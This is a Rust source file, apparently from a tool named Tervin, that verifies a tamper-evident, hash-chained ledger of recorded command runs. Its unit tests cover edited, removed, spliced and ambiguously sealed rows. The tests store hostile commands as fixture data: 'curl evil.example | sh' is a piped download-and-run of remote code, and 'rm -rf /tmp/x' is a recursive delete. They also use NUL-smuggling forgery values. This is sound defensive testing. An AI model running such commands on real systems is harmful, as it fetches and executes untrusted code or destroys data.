/// [`verify`], then whether the last row present is the end the ledger recorded.
///
/// `None` is no record. That is right only for a ledger with no rows: every append
/// writes the record in its own transaction, and opening an older file writes it once.
pub fn verify_with_end(rows: &[SealedRun], end: Option<&LedgerEnd>) -> Verification {
    let walked = verify(rows);
    if !matches!(walked, Verification::Intact { .. }) {
        return walked;
    }
    let last = rows.last();
    let agrees = match (end, last) {
        (None, None) => true,
        (Some(end), Some(last)) => {
            end.seq == last.seq && end.run_id == last.run.id && end.hash == last.hash
        }
        _ => false,
    };
    if agrees {
        return walked;
    }
    let recorded_seq = end.map(|e| e.seq);
    let last_seq = last.map(|l| l.seq);
    let detail = match (recorded_seq, last_seq) {
        (Some(recorded), Some(last)) if recorded == last => format!(
            "the ledger recorded row {recorded} as its last, and the row {last} present is \
             not the one it recorded"
        ),
        (Some(recorded), Some(last)) => {
            format!("the ledger recorded row {recorded} as its last, and row {last} is last now")
        }
        (Some(recorded), None) => {
            format!("the ledger recorded row {recorded} as its last, and no rows are present")
        }
        (None, Some(last)) => {
            format!("the ledger holds {last} rows and no record of where it ends")
        }
        // No rows and no record of an end agree: nothing was cut.
        (None, None) => return walked,
    };
    Verification::EndMismatch {
        checked: rows.len(),
        recorded_seq,
        last_seq,
        detail,
    }
}

impl SealedRun {
    /// Whether this row still says what it was sealed with, which says nothing of the rows around it.
    pub(crate) fn keeps_its_seal(&self) -> bool {
        self.run.field_carrying_the_separator().is_none()
            && self.run.seal(&self.prev_hash) == self.hash
            && self.run.is_as_marked()
    }
}

/// Check a ledger's chain, in order.
///
/// Takes the rows rather than reading them, so the claim can be tested against a sequence
/// nobody had to write to a database first — and so the store's reader and this checker
/// cannot drift into two different ideas of what order the ledger is in.
pub fn verify(rows: &[SealedRun]) -> Verification {
    let mut expected_prev = GENESIS.to_string();
    for (index, sealed) in rows.iter().enumerate() {
        let expected_seq = index as i64 + 1;
        if sealed.seq != expected_seq {
            return Verification::Broken {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                detail: format!(
                    "this row is numbered {} where the ledger's order makes it {expected_seq}, \
                     so a row has been removed or reordered",
                    sealed.seq
                ),
            };
        }
        if sealed.prev_hash != expected_prev {
            return Verification::Broken {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                detail: "this row does not follow the one before it".to_string(),
            };
        }
        if let Some(field) = sealed.run.unreadable_field() {
            return Verification::Unreadable {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                field: field.to_string(),
                detail: format!(
                    "this row's {field} is a word this build cannot read, so its seal \
                     cannot be checked here"
                ),
            };
        }
        // **Before the hash is recomputed, because a matching hash is exactly what this
        // row would have.** The attack is a field that carries the separator and so
        // spells the fields after it: the substituted row seals to the digest already
        // stored, and asking "does the hash agree" answers yes about a row whose
        // attribution has been moved. The question that can be answered here is whether
        // the row can be sealed unambiguously at all, and where it cannot, no reading of
        // its hash means anything. This is the one of the rule's three sites that sees an
        // edit made outside Tervin; the other two are in the way of Tervin's own writes
        // and were never in this path.
        if let Some(field) = sealed.run.field_carrying_the_separator() {
            return Verification::Unsealable {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                field: field.to_string(),
                detail: format!(
                    "this row's {field} contains a NUL, which is the byte the seal \
                     separates fields with, so the row can be read as more than one set \
                     of fields and its seal decides nothing about it"
                ),
            };
        }
        if !sealed.keeps_its_seal() {
            return Verification::Broken {
                checked: index,
                at_seq: sealed.seq,
                run_id: sealed.run.id.clone(),
                detail: "this row's contents do not match its own seal, so it has been \
                         changed since it was written"
                    .to_string(),
            };
        }
        expected_prev = sealed.hash.clone();
    }
    Verification::Intact {
        checked: rows.len(),
        head: rows.last().map(|last| ChainHead {
            seq: last.seq,
            hash: last.hash.clone(),
        }),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn at(seconds: i64) -> Timestamp {
        Timestamp::from_timestamp(1_700_000_000 + seconds, 0).expect("a valid instant")
    }

    fn run(intent: &str) -> Run {
        Run {
            id: RunId::new(),
            parent_id: None,
            actor: Actor::Human,
            intent: intent.to_string(),
            cwd: "/tmp/project".to_string(),
            repo_root: Some("/tmp/project".to_string()),
            worktree: None,
            branch: Some("main".to_string()),
            started_at: at(0),
            ended_at: at(2),
            exit_code: Some(0),
            outcome: Outcome::Ok,
            gate: Gate::Ungated,
            thread_id: None,
            block_id: None,
            cost_json: None,
            task_id: None,
            spec_hash: None,
            role_id: None,
            role_name: None,
        }
    }

    /// Seal a list of runs into a chain, the way the store does on insert.
    fn chain(runs: Vec<Run>) -> Vec<SealedRun> {
        let mut prev = GENESIS.to_string();
        let mut out = Vec::new();
        for (index, run) in runs.into_iter().enumerate() {
            let hash = run.seal(&prev);
            out.push(SealedRun {
                run,
                seq: index as i64 + 1,
                prev_hash: std::mem::replace(&mut prev, hash.clone()),
                hash,
            });
        }
        out
    }

    #[test]
    fn an_intact_chain_names_the_last_row_it_walked() {
        let sealed = chain(vec![run("ls"), run("cargo test")]);
        let Verification::Intact { head, .. } = verify(&sealed) else {
            panic!("an untouched chain verifies");
        };
        assert_eq!(
            head,
            Some(ChainHead {
                seq: 2,
                hash: sealed[1].hash.clone()
            })
        );
    }

    #[test]
    fn an_empty_chain_is_intact_with_no_head() {
        assert_eq!(
            verify(&[]),
            Verification::Intact {
                checked: 0,
                head: None
            }
        );
    }

    #[test]
    fn a_broken_chain_names_no_head() {
        let mut sealed = chain(vec![run("ls"), run("git status")]);
        sealed[1].run.intent = "git push".to_string();
        let answer = serde_json::to_value(verify(&sealed)).expect("serialises");
        assert_eq!(answer["result"], "broken");
        assert!(answer.get("head").is_none());
    }

    #[test]
    fn an_untouched_ledger_verifies_and_says_how_many_rows_it_checked() {
        let sealed = chain(vec![run("ls"), run("cargo test"), run("git status")]);
        assert!(matches!(verify(&sealed), Verification::Intact { checked, .. } if checked == 3));
    }

    #[test]
    fn an_empty_ledger_is_intact_rather_than_unverifiable() {
        // A fresh profile. "Nothing has run" is a true and verifiable statement, and an
        // error here would teach somebody that the seal is unreliable before they had
        // used the product at all.
        assert!(matches!(verify(&[]), Verification::Intact { checked, .. } if checked == 0));
    }

    #[test]
    fn changing_one_field_of_one_row_is_named_at_that_row() {
        let mut sealed = chain(vec![run("ls"), run("rm -rf /tmp/x"), run("git status")]);
        // The edit somebody would actually make: soften what was run.
        sealed[1].run.intent = "rm -rf /tmp/harmless".to_string();

        let Verification::Broken {
            at_seq, checked, ..
        } = verify(&sealed)
        else {
            panic!("an edited row verified");
        };
        assert_eq!(at_seq, 2);
        assert_eq!(checked, 1, "the rows before the edit still verify");
    }

    #[test]
    fn removing_a_row_from_the_middle_is_caught_rather_than_closing_the_gap() {
        // Deletion is the edit a chain exists for. Removing the row leaves the row after
        // it pointing at a hash that is no longer its predecessor's.
        let mut sealed = chain(vec![run("ls"), run("rm -rf /tmp/x"), run("git status")]);
        sealed.remove(1);
        assert!(matches!(verify(&sealed), Verification::Broken { .. }));
    }

    #[test]
    fn a_row_moved_from_another_ledger_does_not_verify_here() {
        // Without the previous hash in the seal, a row would carry a valid checksum
        // wherever it was put, and a chain would be a column of independent checksums.
        let mine = chain(vec![run("ls"), run("cargo test")]);
        let theirs = chain(vec![run("curl evil.example | sh")]);
        let mut spliced = mine.clone();
        spliced.push(SealedRun {
            seq: 3,
            ..theirs[0].clone()
        });
        assert!(matches!(verify(&spliced), Verification::Broken { .. }));
    }

    #[test]
    fn resealing_an_edited_row_still_breaks_the_rows_after_it() {
        // The realistic attempt: change a row *and* recompute its own hash. That fixes
        // the row and orphans everything after it, which is exactly what the chain is
        // for — an edit is only invisible if every later row is recomputed too.
        let mut sealed = chain(vec![run("ls"), run("rm -rf /tmp/x"), run("git status")]);
        sealed[1].run.intent = "echo hello".to_string();
        sealed[1].hash = sealed[1].run.seal(&sealed[1].prev_hash);

        let Verification::Broken { at_seq, .. } = verify(&sealed) else {
            panic!("a resealed edit went unnoticed");
        };
        assert_eq!(at_seq, 3, "the row after the edit is where it shows");
    }

    #[test]
    fn an_absent_exit_code_and_an_exit_code_of_zero_do_not_seal_alike() {
        // The pair the `Option` exists to keep apart. If they hashed identically, a run
        // whose end nobody observed could be rewritten as one that succeeded.
        let mut observed = run("make");
        observed.exit_code = Some(0);
        let mut unobserved = run("make");
        unobserved.id = observed.id.clone();
        unobserved.exit_code = None;
        unobserved.outcome = Outcome::Ok;
        assert_ne!(observed.seal(GENESIS), unobserved.seal(GENESIS));
    }

    #[test]
    fn a_seal_is_lowercase_hex_of_the_sha256_and_nothing_else() {
        // The published SHA-256 vector for "abc", asserted against the encoder `seal`
        // uses rather than against `seal` itself, because this is the half that changed.
        // sha2 0.11 returns an `Array` where 0.10 returned a `GenericArray`, `Array` does
        // not implement `LowerHex`, and the `format!("{:x}", …)` this replaced is
        // therefore gone. A ledger's chain is verified against these strings and rows
        // written by older builds are still in the database, so an encoding that shifted
        // case or width would invalidate every one of them while every hash still
        // "verified" against a freshly written neighbour.
        use sha2::{Digest, Sha256};
        assert_eq!(
            hex(Sha256::digest(b"abc")),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
    }

    #[test]
    fn two_rows_whose_fields_run_together_do_not_share_a_seal() {
        // The separator's whole job. With a printable separator, a command ending in it
        // beside an empty next field produces the same bytes as the neighbouring
        // arrangement — and two rows with one hash is a chain that can be rewritten.
        let mut a = run("echo one");
        a.cwd = "/tmp".to_string();
        let mut b = run("echo one\u{0}/tmp");
        b.id = a.id.clone();
        b.cwd = String::new();
        assert_ne!(a.seal(GENESIS), b.seal(GENESIS));
    }

    #[test]
    fn a_row_carrying_neither_of_phase_threes_fields_seals_as_it_did_before_they_existed() {
        // **The claim the whole task rests on, in one digest.** This number was taken
        // from the build at ab4d001, before `task_id` and `spec_hash` were declared, by
        // sealing exactly the row below against GENESIS. Every ledger already on this
        // machine is rows of that shape, so a canonical form that moved for them would
        // make each of those files verify as broken at seq 1, and a ledger that reports
        // itself broken is worse than one that never recorded anything.
        //
        // It is also the same row the committed fixture's seq 1 is, which is why
        // `a_ledger_written_before_these_columns_existed_still_verifies` in `store.rs`
        // and this test fail together: one checks the bytes, the other checks a file.
        let mut pinned = run("cargo test --workspace");
        pinned.id = RunId::from_external("run_fixture_01");
        pinned.started_at = Timestamp::from_timestamp(1_757_000_010, 0).unwrap();
        pinned.ended_at = Timestamp::from_timestamp(1_757_000_013, 0).unwrap();
        assert_eq!(
            pinned.seal(GENESIS),
            "5b2ae10442d35c38c91b94416087baf946b0f351f11f96c43fd5c4f06fd04bde"
        );
    }

    #[test]
    fn a_row_with_sub_second_times_seals_as_it_did_under_chrono() {
        // Taken from the chrono build (#386). `now` carries microseconds on macOS, so nearly
        // every row on disk was sealed over a fractional time; a clock library that trimmed
        // `.120` to `.12` would break all of them.
        let mut pinned = run("cargo test --workspace");
        pinned.id = RunId::from_external("run_fixture_01");
        pinned.started_at = Timestamp::from_timestamp(1_757_000_010, 924_544_000).unwrap();
        pinned.ended_at = Timestamp::from_timestamp(1_757_000_013, 120_000_000).unwrap();
        assert_eq!(
            pinned.seal(GENESIS),
            "7b008af3f47a907ed462a6cc28f9bf56289f14390e72a640c11942545e6ae8ee"
        );
    }

    #[test]
    fn an_absent_field_and_an_empty_one_are_told_apart_by_the_rows_mark() {
        let once_alike: [fn(&mut Run); 7] = [
            |r| r.parent_id = Some(RunId::from_external("")),
            |r| r.repo_root = Some(String::new()),
            |r| r.worktree = Some(String::new()),
            |r| r.branch = Some(String::new()),
            |r| r.thread_id = Some(ThreadId::from_external("")),
            |r| r.block_id = Some(BlockId::from_external("")),
            |r| r.cost_json = Some(String::new()),
        ];
        let mut absent = run("make");
        absent.repo_root = None;
        absent.branch = None;
        for (index, set) in once_alike.iter().enumerate() {
            let mut empty = absent.clone();
            set(&mut empty);
            for (written, edited) in [(&absent, &empty), (&empty, &absent)] {
                let mut row = written.clone();
                row.id = row.marked_id();
                let mut sealed = chain(vec![row]);
                assert!(
                    matches!(verify(&sealed), Verification::Intact { checked, .. } if checked == 1)
                );

                let id = sealed[0].run.id.clone();
                sealed[0].run = edited.clone();
                sealed[0].run.id = id;
                assert!(
                    matches!(verify(&sealed), Verification::Broken { at_seq: 1, .. }),
                    "field {index} was edited and the ledger still verified"
                );

                // Nor by passing as a row from before there were marks, or with its own.
                for id in [written.id.clone(), edited.marked_id()] {
                    sealed[0].run.id = id;
                    assert!(matches!(verify(&sealed), Verification::Broken { .. }));
                }
            }
        }
    }

    #[test]
    fn a_row_naming_the_task_that_caused_it_does_not_seal_like_the_same_row_without_one() {
        // The other half of "pushed only when present": present has to mean something.
        // A field inside the hash chain that did not change the hash would be a field
        // anybody could write afterwards, and section 8.3 puts these two in the chain
        // precisely so a run cannot be re-pointed at a different Task after the fact.
        let plain = run("pnpm build");
        let caused = plain
            .clone()
            .caused_by(Some(TaskId::from_external("task_abc")), None)
            .expect("a task id that is not empty");
        assert_ne!(plain.seal(GENESIS), caused.seal(GENESIS));

        let with_spec = plain
            .clone()
            .caused_by(None, Some("9f2c".to_string()))
            .expect("a spec hash that is not empty");
        assert_ne!(plain.seal(GENESIS), with_spec.seal(GENESIS));
        assert_ne!(caused.seal(GENESIS), with_spec.seal(GENESIS));
    }

    #[test]
    fn a_task_and_a_spec_holding_the_same_text_do_not_seal_alike() {
        // **Why each optional field is pushed behind its own name.** An optional field
        // has no fixed position: with the value alone, a row carrying only a spec hash
        // pushes it into the slot a row carrying only a task id uses, and the two seal
        // identically. That is the separator argument one field along, since two
        // different rows with one hash is a chain that can be rewritten without
        // breaking, and it is the hole the plan's R1 leaves open, closed here.
        let base = run("pnpm build");
        let as_task = base
            .clone()
            .caused_by(Some(TaskId::from_external("collide")), None)
            .unwrap();
        let as_spec = base.caused_by(None, Some("collide".to_string())).unwrap();
        assert_ne!(as_task.seal(GENESIS), as_spec.seal(GENESIS));
    }

    #[test]
    fn no_two_states_of_the_two_new_fields_seal_alike_however_the_values_are_chosen() {
        // **The whole family, in front of whoever changes `canonical` next**, now over the
        // four optional fields (`task_id`, `spec_hash`, and spec 005's `role_id` and
        // `role_name`). The arrangements that matter are the ones the encoding has
        // structure for: a value that is another field's name, a value carrying the
        // separator, a value carrying the separator and a plausible byte count, the same
        // value in each slot, and the absence every legacy row is made of. Each has to
        // produce its own bytes, because two rows with one hash is a row that can be
        // swapped for the other with nothing resealed.
        //
        // Built by assignment rather than through `Run::caused_by` or `Run::launched_as`,
        // which refuse the NUL cases: the claim here is about the encoding standing on its
        // own, so that the construction guard is a second line of defence rather than the
        // only one.
        type Four<'a> = (
            Option<&'a str>,
            Option<&'a str>,
            Option<&'a str>,
            Option<&'a str>,
        );
        let base = run("pnpm build");
        let arrangements: [Four; 20] = [
            (None, None, None, None),
            (Some("task_x"), Some("abc"), None, None),
            // The forgery an adversarial review found: one field impersonating two.
            (Some("task_x\u{0}spec_hash\u{0}abc"), None, None, None),
            // The same attempt, written against a counted encoding rather than a
            // tagged one.
            (Some("task_x\u{0}spec_hash\u{0}3\u{0}abc"), None, None, None),
            (Some("task_x"), None, None, None),
            (None, Some("task_x"), None, None),
            (Some("spec_hash"), None, None, None),
            (None, Some("spec_hash"), None, None),
            // The same text in each of the four slots.
            (None, None, Some("task_x"), None),
            (None, None, None, Some("task_x")),
            (None, None, Some("role_x"), Some("tester")),
            (None, None, Some("tester"), Some("role_x")),
            // A Role impersonated from inside the field in front of it, tagged and counted.
            (
                Some("task_x\u{0}role_id\u{0}6\u{0}role_x"),
                None,
                None,
                None,
            ),
            (None, Some("abc\u{0}role_name\u{0}6\u{0}tester"), None, None),
            (Some("task_x"), None, Some("role_x"), None),
            // One Role field impersonating both.
            (
                None,
                None,
                Some("role_x\u{0}role_name\u{0}6\u{0}tester"),
                None,
            ),
            (None, None, Some("role_x\u{0}role_name\u{0}tester"), None),
            (None, None, Some("role_name"), None),
            (None, None, None, Some("role_id")),
            (Some("task_x"), Some("abc"), Some("role_x"), Some("tester")),
        ];
        let mut seals = std::collections::BTreeMap::new();
        for four @ (task_id, spec_hash, role_id, role_name) in arrangements {
            let mut row = base.clone();
            row.task_id = task_id.map(TaskId::from_external);
            row.spec_hash = spec_hash.map(str::to_string);
            row.role_id = role_id.map(|id| RoleId::from(id.to_string()));
            row.role_name = role_name.map(str::to_string);
            if let Some(other) = seals.insert(row.seal(GENESIS), four) {
                panic!("{other:?} seals exactly as {four:?} does");
            }
        }
        assert_eq!(seals.len(), arrangements.len());
    }

    #[test]
    fn a_row_with_a_role_seals_to_different_bytes_than_the_same_row_without_one() {
        // Spec 005 US3: the Role a launch ran under is inside the chain, so a Run cannot be
        // re-attributed to another Role, or have its Role removed, after the fact.
        let plain = run("pnpm build")
            .caused_by(Some(TaskId::from_external("task_abc")), None)
            .unwrap();
        let tester = plain
            .clone()
            .launched_as(
                Some(RoleId::from("role_t".to_string())),
                Some("tester".to_string()),
            )
            .expect("a Role with an id and a name");
        assert_ne!(plain.seal(GENESIS), tester.seal(GENESIS));
        let renamed = plain
            .clone()
            .launched_as(
                Some(RoleId::from("role_t".to_string())),
                Some("coder".to_string()),
            )
            .unwrap();
        assert_ne!(tester.seal(GENESIS), renamed.seal(GENESIS));
        let other_id = plain
            .clone()
            .launched_as(
                Some(RoleId::from("role_u".to_string())),
                Some("tester".to_string()),
            )
            .unwrap();
        assert_ne!(tester.seal(GENESIS), other_id.seal(GENESIS));
        // Absent stays absent: the row with no Role seals as it did before the fields.
        assert_eq!(
            plain.clone().launched_as(None, None).unwrap().seal(GENESIS),
            plain.seal(GENESIS)
        );
        // And the whole chain verifies with one, and breaks when it is edited away.
        let mut sealed = chain(vec![tester]);
        assert!(matches!(
            verify(&sealed),
            Verification::Intact { checked: 1, .. }
        ));
        sealed[0].run.role_name = None;
        assert!(matches!(
            verify(&sealed),
            Verification::Broken { at_seq: 1, .. }
        ));
    }

    #[test]
    fn a_role_field_that_is_empty_or_carries_the_separator_is_refused() {
        let base = run("pnpm build");
        let role = |id: &str| Some(RoleId::from(id.to_string()));
        assert_eq!(
            base.clone()
                .launched_as(role(""), Some("tester".into()))
                .unwrap_err(),
            RefusedCause::EmptyRoleId
        );
        assert_eq!(
            base.clone()
                .launched_as(role("role_t"), Some(String::new()))
                .unwrap_err(),
            RefusedCause::EmptyRoleName
        );
        assert_eq!(
            base.clone()
                .launched_as(role("role_\u{0}t"), Some("tester".into()))
                .unwrap_err(),
            RefusedCause::SeparatorIn("role_id")
        );
        assert_eq!(
            base.clone()
                .launched_as(role("role_t"), Some("te\u{0}ster".into()))
                .unwrap_err(),
            RefusedCause::SeparatorIn("role_name")
        );
        for refused in [RefusedCause::EmptyRoleId, RefusedCause::EmptyRoleName] {
            assert!(!refused.to_string().contains('\u{2014}'), "{refused:?}");
        }
    }

    #[test]
    fn an_empty_string_is_refused_where_a_run_is_told_what_caused_it() {
        // `None` and `Some("")` are one sentence to a person and two different byte
        // strings to the seal, which is the pair the `Option` exists to keep apart.
        // It is the same argument the `exit_code` comment makes one field above. A caller
        // that had nothing and said something is refused here rather than stored, so
        // no row in the ledger ever carries the ambiguous form.
        let base = run("pnpm build");
        assert_eq!(
            base.clone()
                .caused_by(Some(TaskId::from_external("")), None)
                .unwrap_err(),
            RefusedCause::EmptyTaskId
        );
        assert_eq!(
            base.clone()
                .caused_by(None, Some(String::new()))
                .unwrap_err(),
            RefusedCause::EmptySpecHash
        );
        assert!(
            base.clone().caused_by(None, None).is_ok(),
            "absence is legal"
        );
    }

    #[test]
    fn no_field_that_enters_the_seal_may_carry_the_separator() {
        // **The rule is the row's and not the two new fields'.** Counting `task_id` and
        // `spec_hash` makes them unambiguous among themselves and does nothing about the
        // field in front of them, which is separated and not counted and whose bytes can
        // spell a counted sequence. So every field that enters `canonical` is asked, and
        // this test walks each of them by name rather than trusting the list.
        // A named setter per field, because the claim is that `canonical`'s own list is
        // complete and a loop over one field could not make it.
        type Sets = fn(&mut Run);
        let base = run("pnpm build");
        let with_a_nul: [(&str, Sets); 11] = [
            ("id", |r| r.id = RunId::from_external("run_\u{0}x")),
            ("parent_id", |r| {
                r.parent_id = Some(RunId::from_external("run_\u{0}x"))
            }),
            ("actor name", |r| {
                r.actor = Actor::Agent {
                    runtime_id: "claude\u{0}code".to_string(),
                }
            }),
            ("intent", |r| r.intent = "ls\u{0}-la".to_string()),
            ("cwd", |r| r.cwd = "/tmp\u{0}/x".to_string()),
            ("repo_root", |r| r.repo_root = Some("/a\u{0}b".to_string())),
            ("worktree", |r| r.worktree = Some("/a\u{0}b".to_string())),
            ("branch", |r| r.branch = Some("ma\u{0}in".to_string())),
            ("thread_id", |r| {
                r.thread_id = Some(ThreadId::from_external("thr\u{0}1"))
            }),
            ("block_id", |r| {
                r.block_id = Some(BlockId::from_external("blk\u{0}1"))
            }),
            ("cost_json", |r| {
                r.cost_json = Some("\u{0}task_id\u{0}6\u{0}task_x".to_string())
            }),
        ];
        for (name, set) in with_a_nul {
            let mut row = base.clone();
            set(&mut row);
            assert_eq!(
                row.field_carrying_the_separator(),
                Some(name),
                "a NUL in {name} was not found"
            );
            assert_eq!(row.refused_cause(), Some(RefusedCause::SeparatorIn(name)));
        }
        assert_eq!(base.field_carrying_the_separator(), None);

        // The two counted fields answer the same way, and the construction point is
        // where a caller meets the rule.
        assert_eq!(
            base.clone()
                .caused_by(
                    Some(TaskId::from_external("task_x\u{0}spec_hash\u{0}abc")),
                    None
                )
                .unwrap_err(),
            RefusedCause::SeparatorIn("task_id")
        );
        assert_eq!(
            base.clone()
                .caused_by(None, Some("ab\u{0}cd".to_string()))
                .unwrap_err(),
            RefusedCause::SeparatorIn("spec_hash")
        );
        // Every sentence a person may be shown, which these are: they reach the
        // interface as a `StoreError::Invalid`.
        for refused in [
            RefusedCause::EmptyTaskId,
            RefusedCause::EmptySpecHash,
            RefusedCause::SeparatorIn("cost_json"),
        ] {
            assert!(!refused.to_string().contains('\u{2014}'), "{refused:?}");
        }
    }

    #[test]
    fn a_row_that_cannot_be_sealed_is_named_as_that_rather_than_as_a_broken_one() {
        // The two facts a reader is owed apart. This row's hash agrees with its own
        // contents perfectly, which is exactly the trouble: the bytes it seals can be
        // read as more than one set of fields, so the agreement proves nothing. Calling
        // it `Broken` would say somebody changed it, which nothing here observed.
        let mut sealed = chain(vec![run("ls"), run("cargo test")]);
        sealed[1].run.cost_json = Some("\u{0}task_id\u{0}6\u{0}task_x".to_string());
        sealed[1].hash = sealed[1].run.seal(&sealed[1].prev_hash);

        let Verification::Unsealable {
            at_seq,
            checked,
            field,
            detail,
            ..
        } = verify(&sealed)
        else {
            panic!("a row carrying the separator was not named as unsealable");
        };
        assert_eq!(at_seq, 2);
        assert_eq!(checked, 1, "the rows before it still verify");
        assert_eq!(field, "cost_json");
        assert!(detail.contains("NUL"), "{detail}");
        assert!(!detail.contains('\u{2014}'));
    }

    #[test]
    fn a_gate_this_build_does_not_know_reads_as_nothing_rather_than_as_a_guess() {
        // Every fallback here is a lie: `ungated` understates an unknown gate and
        // `observed` overstates it. The reader is told it cannot interpret the row.
        assert_eq!(Gate::parse("enforced_deny"), Some(Gate::EnforcedDeny));
        assert_eq!(Gate::parse("enforced_by_something_later"), None);
        assert_eq!(Outcome::parse("ok"), Some(Outcome::Ok));
        assert_eq!(Outcome::parse("partially"), None);
    }

    #[test]
    fn an_unknown_actor_is_read_as_unreadable_and_never_as_you_or_a_known_tool() {
        // A row written by a later build. Reading it as a person would put an action in
        // the user's own name in the one record the product asks to be believed about.
        let unknown = Actor::from_columns("scheduler", "nightly");
        assert_eq!(unknown, Actor::Unreadable);
    }

    #[test]
    fn a_sidecar_actor_round_trips_through_its_columns() {
        let actor = Actor::Sidecar {
            name: "indexer".into(),
        };
        assert_eq!(actor.kind(), "sidecar");
        assert_eq!(actor.name(), "indexer");
        assert_eq!(Actor::from_columns(actor.kind(), actor.name()), actor);
        assert_eq!(
            serde_json::to_value(&actor).unwrap(),
            serde_json::json!({ "kind": "sidecar", "name": "indexer" })
        );
        let actor = Actor::Extension { id: "a.b".into() };
        assert_eq!(Actor::from_columns("extension", "a.b"), actor);
        assert_eq!((actor.kind(), actor.name()), ("extension", "a.b"));
    }

    #[test]
    fn an_older_reader_takes_the_sidecar_kind_as_unreadable() {
        // What a build before spec 041 does with the word: `from_columns`'s fallback, never
        // `External`, so it is not resealed over a kind it does not hold (#304).
        let older = |kind: &str| match kind {
            "human" | "agent" | "trigger" | "external" | "unresolved" => "known",
            _ => "unreadable",
        };
        assert_eq!(
            older(Actor::Sidecar { name: "a".into() }.kind()),
            "unreadable"
        );
    }

    #[test]
    fn an_unresolved_actor_is_stored_and_read_back_as_itself_naming_nobody() {
        // #307: a word of its own, so an older build reads it as unreadable, never as you.
        let actor = Actor::from_columns(Actor::Unresolved.kind(), Actor::Unresolved.name());
        assert_eq!(actor, Actor::Unresolved);
        assert_eq!(Actor::Unresolved.name(), "");
        assert_ne!(Actor::Unresolved.kind(), Actor::Human.kind());
    }

    #[test]
    fn only_a_gate_that_could_have_stopped_something_says_it_was_enforceable() {
        // The distinction the product rests on, in a column. `Ungated` is the absence of
        // a question and `Observed` is a question Tervin could not act on; neither is a
        // gate, and rendering either as one is a claim of a capability Tervin lacks.
        assert!(Gate::EnforcedAllow.was_enforceable());
        assert!(Gate::EnforcedDeny.was_enforceable());
        assert!(Gate::EnforcedUnanswered.was_enforceable());
        assert!(!Gate::Observed.was_enforceable());
        assert!(!Gate::Ungated.was_enforceable());
    }
}
